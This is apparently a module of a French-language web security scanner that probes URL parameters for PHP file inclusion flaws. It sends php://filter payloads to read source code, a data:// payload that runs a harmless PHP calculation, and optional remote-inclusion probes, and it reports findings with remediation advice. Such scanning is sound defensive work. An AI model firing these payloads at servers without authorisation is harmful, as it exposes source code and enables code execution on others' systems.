"""Inclusion de fichier : wrappers PHP (LFI) et inclusion de fichier distant (RFI).

Par défaut : lecture seule (php://filter) et détection des messages d'erreur d'include().
En mode agressif : preuve d'exécution inoffensive (data://, affiche un nombre calculé).
Avec --rfi-url : inclusion d'un fichier témoin que VOUS hébergez.
"""
from __future__ import annotations

import base64
import re

from ..models import Finding
from .traversal import _targets, _with_param

CAT = "Inclusion de fichier (LFI / RFI)"
MARKER = "wsc-42378"  # 6*7*1009 : n'apparaît que si le PHP est réellement exécuté
PROOF = "<?php echo 'wsc-'.(6*7*1009);?>"
CANARY = "http://webscan-rfi.invalid/probe.txt"  # domaine réservé : aucune requête ne sort sur Internet
INCLUDE_ERROR = re.compile(
    r"(?:include|require)(?:_once)?(?:\(\)|\([^)\n]*webscan-rfi)[^\n]{0,200}?"
    r"(?:failed to open stream|Failed to open stream|Failed opening|wrapper is disabled)", re.I)
B64 = re.compile(r"[A-Za-z0-9+/]{24,}={0,2}")
REFS = ["https://owasp.org/www-project-web-security-testing-guide/v42/4-Web_Application_Security_Testing/07-Input_Validation_Testing/11.1-Testing_for_Local_File_Inclusion",
        "https://www.php.net/manual/fr/filesystem.configuration.php"]
FIX = ("Ne jamais passer une entrée utilisateur à include/require : utiliser une liste blanche de pages, "
       "et désactiver allow_url_include (et allow_url_fopen si possible).")


def _php_source(text: str) -> str:
    for chunk in B64.findall(text):
        try:
            decoded = base64.b64decode(chunk + "=" * (-len(chunk) % 4)).decode("utf-8", "replace")
        except ValueError:
            continue
        if "<?php" in decoded:
            return decoded
    return ""


def run(ctx) -> list[Finding]:
    out: list[Finding] = []
    targets = _targets(ctx, int(ctx.options.get("max_params", 40)))
    aggressive = bool(ctx.options.get("aggressive"))
    rfi_url = (ctx.options.get("rfi_url") or "").strip()

    def fetch(url, param, value):
        try:
            return ctx.client.get(_with_param(url, param, value))
        except Exception as exc:
            if type(exc).__name__ == "BudgetExceeded":
                raise
            return None

    def add(fid, title, sev, desc, param, payload, r, proof):
        out.append(Finding(fid, f"{title} (paramètre « {param} »)", sev, CAT, desc, FIX,
                           evidence=f"{param}={payload}\n{proof}", url=r.url, references=REFS))

    for url, param in targets:
        try:
            baseline = ctx.client.get(url).text
        except Exception:
            continue

        for resource in ("index.php", "index"):
            payload = f"php://filter/convert.base64-encode/resource={resource}"
            r = fetch(url, param, payload)
            if r is not None and _php_source(r.text) and not _php_source(baseline):
                add("INC-LFI-WRAPPER", "Lecture du code source par wrapper PHP", "critical",
                    "Le wrapper php://filter est accepté : la réponse contient le code PHP encodé en base64.",
                    param, payload, r, "Code PHP retourné (contenu non reproduit dans le rapport).")
                break

        r = fetch(url, param, CANARY)
        if r is not None and (m := INCLUDE_ERROR.search(re.sub(r"<[^>]+>", "", r.text))) and not INCLUDE_ERROR.search(baseline):
            add("INC-ERROR", "Entrée utilisateur transmise à include()", "high",
                "Une erreur PHP montre que la valeur du paramètre est passée à include()/require().",
                param, CANARY, r, m.group(0)[:300])

        if aggressive:
            payload = "data://text/plain;base64," + base64.b64encode(PROOF.encode()).decode()
            r = fetch(url, param, payload)
            if r is not None and MARKER in r.text and MARKER not in baseline:
                add("INC-RCE", "Exécution de code par inclusion data://", "critical",
                    "Le serveur a exécuté le code PHP fourni dans un flux data:// (preuve : un simple calcul).",
                    param, payload, r, MARKER)

        if rfi_url:
            r = fetch(url, param, rfi_url)
            if r is not None and MARKER in r.text and MARKER not in baseline:
                add("INC-RFI", "Inclusion de fichier distant avec exécution", "critical",
                    "Le serveur a téléchargé votre fichier témoin et l'a exécuté.", param, rfi_url, r, MARKER)
            elif r is not None and PROOF in r.text and PROOF not in baseline:
                add("INC-RFI-CONTENT", "Contenu distant inclus sans exécution", "high",
                    "Le serveur télécharge et affiche un fichier distant choisi par l'utilisateur.", param, rfi_url, r, PROOF)

    notes = [f"{len(targets)} paramètre(s) testé(s) (php://filter, messages d'erreur d'include)."]
    if not aggressive:
        notes.append("Preuve d'exécution data:// non lancée (mode agressif désactivé).")
    if not rfi_url:
        notes.append("Inclusion distante réelle non testée : hébergez un fichier témoin et utilisez --rfi-url.")
    out.append(Finding("INC-SUMMARY", "Couverture du test d'inclusion de fichier", "info", CAT, " ".join(notes)))
    return out
